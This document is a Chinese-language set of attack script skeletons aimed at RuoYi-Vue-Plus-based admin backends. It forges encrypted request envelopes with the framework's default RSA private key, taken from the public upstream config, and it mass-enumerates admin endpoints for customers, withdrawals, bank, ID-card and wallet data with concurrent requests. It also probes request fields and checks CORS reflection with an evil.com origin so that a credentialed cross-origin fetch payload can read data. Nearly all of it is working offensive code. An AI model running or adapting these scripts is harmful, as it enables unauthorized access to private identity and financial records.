# 信封构造与后台模块枚举脚本骨架

## 1. RuoYi-Vue-Plus 5.x/6.x api-decrypt 信封

```python
import base64, json, secrets
from Crypto.Cipher import AES, PKCS1_v1_5
from Crypto.PublicKey import RSA
from Crypto.Util.Padding import pad, unpad

# 服务端 application.yml 的 api-decrypt.privateKey（或从上游仓库现取）
PRIV = "<api-decrypt.privateKey>"
priv = RSA.import_key(base64.b64decode(PRIV))
pub = priv.publickey()


def envelope(body_obj):
    ks = secrets.token_hex(16)                      # 32 字符，别用 16 字节
    raw = json.dumps(body_obj, separators=(",", ":")).encode()
    ct = AES.new(ks.encode(), AES.MODE_ECB).encrypt(pad(raw, 16))
    body = base64.b64encode(ct).decode()
    ek = base64.b64encode(
        PKCS1_v1_5.new(pub).encrypt(base64.b64encode(ks.encode()))
    ).decode()
    return body, ek


def decrypt_resp(resp_text, resp_encrypt_key_header):
    k2 = PKCS1_v1_5.new(priv).decrypt(base64.b64decode(resp_encrypt_key_header), None)
    aes2 = base64.b64decode(k2)
    return unpad(AES.new(aes2, AES.MODE_ECB).decrypt(base64.b64decode(resp_text)), 16).decode()
```

请求时：`headers['encrypt-key'] = ek`，body = `body`（base64 字符串，`Content-Type: application/json`）。
响应若带 `encrypt-key` 头，用 `decrypt_resp` 解。

**默认密钥来源（现取现用，不要硬编码进卡）：**
- 后端：`https://raw.githubusercontent.com/dromara/RuoYi-Vue-Plus/<tag>/ruoyi-admin/src/main/resources/application.yml` → `api-decrypt.privateKey`
- 前端：`https://raw.githubusercontent.com/CrazyLionCat/plus-ui/<branch>/.env.production` → `VITE_APP_RSA_PUBLIC_KEY` / `VITE_APP_RSA_PRIVATE_KEY`（分支 `5.X` / `6.X-Vue`）
- 先验证两边的公私钥是不是同一对：从 priv 导出 pub 与配置里的 publicKey 比对；5.X 与 6.X 是不同的一对

## 2. 错误分态枚举骨架

```python
import concurrent.futures as cf, json, requests

B = "https://target.example"
H = {"User-Agent": "okhttp/3.12.0", "authorization": "Bearer " + TOKEN}
ENTS = ["customer", "order", "recharge", "withdraw", "bank", "idcard", "kyc", "wallet", "vote", "team"]
ACTS = ["list", "getList", "page", "all", "query", "getInfo", "detail", "getById", "export", "count"]


def probe(t):
    ent, act = t
    p = f"/api/admin/{ent}/{act}"
    try:
        r = requests.get(B + p, params={"pageNum": 1, "pageSize": 5}, headers=H, timeout=5, verify=False)
    except Exception:
        return None
    t2 = r.text[:200]
    if "Not Found" in t2 and "path" in t2:
        return None                     # 不存在，不落盘
    kind = ("AUTH" if "认证失败" in t2 else
            "PERM" if "没有访问权限" in t2 else
            "GATE" if "暂无可用线路" in t2 else
            "BIZ" if "请求失败" in t2 else
            "ENC" if "加密数据格式无效" in t2 else
            "DATA" if '"code":200' in t2.replace(" ", "") else "OTHER")
    return {"path": p, "kind": kind, "resp": t2[:160]}


with cf.ThreadPoolExecutor(max_workers=40) as ex:
    for res in ex.map(probe, [(e, a) for e in ENTS for a in ACTS]):
        if res:
            print(res["kind"], res["path"], "|", res["resp"][:100])
```

串行几千个组合会超时；并发 30-40、单次 4-6s、不存在的不落盘。

## 3. DTO 字段探测

```python
for name in ["pageNum", "pageSize", "customerId", "saleId", "level", "isVip", "isFirstRecharge",
             "status", "type", "phone", "keyword", "searchValue", "startTime", "endTime"]:
    r = requests.get(B + "/api/admin/customer/getList", params={name: "abc"}, headers=H, timeout=8, verify=False)
    if "请求失败" not in r.text:
        print(name, r.text[:160])   # 回 convert/NumberFormat = 字段存在且类型已知
```

## 4. CORS 反射验证（组合链前置）

```python
r = requests.options(B + "/api/admin/customer/getList",
                     headers={"Origin": "https://evil.com",
                              "Access-Control-Request-Method": "GET",
                              "Access-Control-Request-Headers": "authorization"}, verify=False)
print(r.status_code, {k: v for k, v in r.headers.items() if k.lower().startswith("access-control")})
```

`Allow-Origin: https://evil.com` + `Allow-Credentials: true` → 载荷里的 `fetch(api,{credentials:'include'})` 跨域带凭证读成立。
